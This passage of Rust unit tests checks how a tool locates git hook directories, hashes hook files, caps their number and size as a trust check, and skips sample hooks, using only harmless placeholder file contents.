        let top = Path::new("/r");
        let common = Path::new("/r/.git");
        assert_eq!(
            hooks_dir(Some(".githooks"), top, common),
            PathBuf::from("/r/.githooks")
        );
        assert_eq!(
            hooks_dir(Some("/abs/hooks"), top, common),
            PathBuf::from("/abs/hooks")
        );
        assert_eq!(
            hooks_dir(Some(""), top, common),
            PathBuf::from("/r/.git/hooks")
        );
        assert_eq!(hooks_dir(None, top, common), PathBuf::from("/r/.git/hooks"));
    }

    #[test]
    fn a_change_past_the_start_of_a_hook_changes_its_hash() {
        let tmp = tempfile::tempdir().unwrap();
        let hook = tmp.path().join("pre-commit");
        let start = "x".repeat(100_000);
        std::fs::write(&hook, format!("{start}a")).unwrap();
        let (one, _) = list_hooks(tmp.path()).unwrap();
        std::fs::write(&hook, format!("{start}b")).unwrap();
        let (two, _) = list_hooks(tmp.path()).unwrap();
        assert_ne!(one[0].digest, two[0].digest);
    }

    #[test]
    fn too_many_or_too_large_hooks_cannot_be_trusted() {
        let tmp = tempfile::tempdir().unwrap();
        for name in ["a", "b", "c"] {
            std::fs::write(tmp.path().join(name), "#!/bin/sh\n").unwrap();
        }
        let (listed, untrustable) = list_hooks_capped(tmp.path(), 2, 1024).unwrap();
        assert_eq!(listed.len(), 2);
        assert!(untrustable.unwrap().contains("holds 3 files"));
        assert_eq!(list_hooks_capped(tmp.path(), 3, 1024).unwrap().1, None);
        std::fs::write(tmp.path().join("b"), "x".repeat(1025)).unwrap();
        let (_, large) = list_hooks_capped(tmp.path(), 3, 1024).unwrap();
        assert!(large.unwrap().contains("larger than"));
        std::fs::write(tmp.path().join("b"), "x".repeat(1024)).unwrap();
        assert_eq!(
            list_hooks_capped(tmp.path(), 3, 1024).unwrap().1,
            None,
            "exactly the cap is fine"
        );
    }

    #[test]
    fn sample_hooks_are_left_out() {
        let tmp = tempfile::tempdir().unwrap();
        std::fs::write(tmp.path().join("pre-commit.sample"), "x").unwrap();
        std::fs::write(tmp.path().join("pre-commit"), "#!/bin/sh\n").unwrap();
        let (hooks, untrustable) = list_hooks(tmp.path()).unwrap();
        assert_eq!(untrustable, None);
        assert_eq!(
            hooks.iter().map(|h| h.name.as_str()).collect::<Vec<_>>(),
            ["pre-commit"]
        );
        assert_eq!(list_hooks(&tmp.path().join("missing")).unwrap().0, []);
    }
}
